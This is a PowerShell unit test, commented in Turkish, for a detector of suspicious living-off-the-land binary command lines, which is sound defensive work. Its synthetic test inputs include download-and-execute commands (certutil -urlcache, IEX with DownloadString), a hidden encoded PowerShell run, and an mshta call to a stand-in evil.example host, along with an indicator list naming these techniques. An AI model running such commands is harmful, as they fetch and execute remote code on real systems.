# Modul 13 birim testi: LOLBin / supheli komut satiri. Sentetik; beklemesiz.
$ErrorActionPreference = 'Stop'
$det = Split-Path $PSScriptRoot -Parent
. (Join-Path $det 'modules\Core.ps1')
. (Join-Path $det 'modules\Mod-Lolbin.ps1')

$pass=0; $fail=0
function Check($name,$cond){ if($cond){$script:pass++;Write-Host "[GECTI] $name" -ForegroundColor Green}else{$script:fail++;Write-Host "[KALDI] $name" -ForegroundColor Red} }

function P($procId,$name,$cmd){ [pscustomobject]@{ Pid=$procId; Name=$name; CommandLine=$cmd; Path="C:\Windows\System32\$name" } }

$ind = @('-encodedcommand','frombase64string','downloadstring','-urlcache','scrobj.dll')
$names = @('certutil.exe','mshta.exe','rundll32.exe')

# 1) Guclu gosterge (-EncodedCommand) -> High
$r1 = @(Invoke-LolbinAnalysis -Inventory @( (P 200 'powershell.exe' 'powershell -NoP -W Hidden -EncodedCommand ZQBjAGgA') ) -CmdIndicators $ind -LolbinNames $names)
Check '1 -EncodedCommand -> High' ($r1.Count -eq 1 -and $r1[0].Severity -eq 'High')

# 2) certutil -urlcache (indirme) -> High (guclu gosterge)
$r2 = @(Invoke-LolbinAnalysis -Inventory @( (P 201 'certutil.exe' 'certutil -urlcache -split -f http://x/y.exe') ) -CmdIndicators $ind -LolbinNames $names)
Check '2 certutil -urlcache -> High' ($r2.Count -eq 1 -and $r2[0].Severity -eq 'High')

# 3) LOLBin + URL ama guclu gosterge yok -> Medium
$r3 = @(Invoke-LolbinAnalysis -Inventory @( (P 202 'mshta.exe' 'mshta https://evil.example/p') ) -CmdIndicators $ind -LolbinNames $names)
Check '3 LOLBin + URL -> Medium' ($r3.Count -eq 1 -and $r3[0].Severity -eq 'Medium')

# 4) Zararsiz komut -> 0 bulgu
$r4 = @(Invoke-LolbinAnalysis -Inventory @( (P 203 'notepad.exe' 'notepad C:\x\not.txt') ) -CmdIndicators $ind -LolbinNames $names)
Check '4 zararsiz -> 0 bulgu' ($r4.Count -eq 0)

# 5) Buyuk/kucuk harf duyarsiz (DownloadString)
$r5 = @(Invoke-LolbinAnalysis -Inventory @( (P 204 'powershell.exe' 'IEX (New-Object Net.WebClient).DownloadString("http://x")') ) -CmdIndicators $ind -LolbinNames $names)
Check '5 DownloadString (karma harf) -> High' ($r5.Count -ge 1 -and $r5[0].Severity -eq 'High')

# 6) Bos CmdIndicators -> yanlis pozitif yok
$r6 = @(Invoke-LolbinAnalysis -Inventory @( (P 205 'certutil.exe' 'certutil -dump x') ) -CmdIndicators @() -LolbinNames $names)
Check '6 bos gosterge -> 0 bulgu' ($r6.Count -eq 0)

Write-Host ("SONUC: {0} gecti, {1} kaldi" -f $pass,$fail) -ForegroundColor Cyan
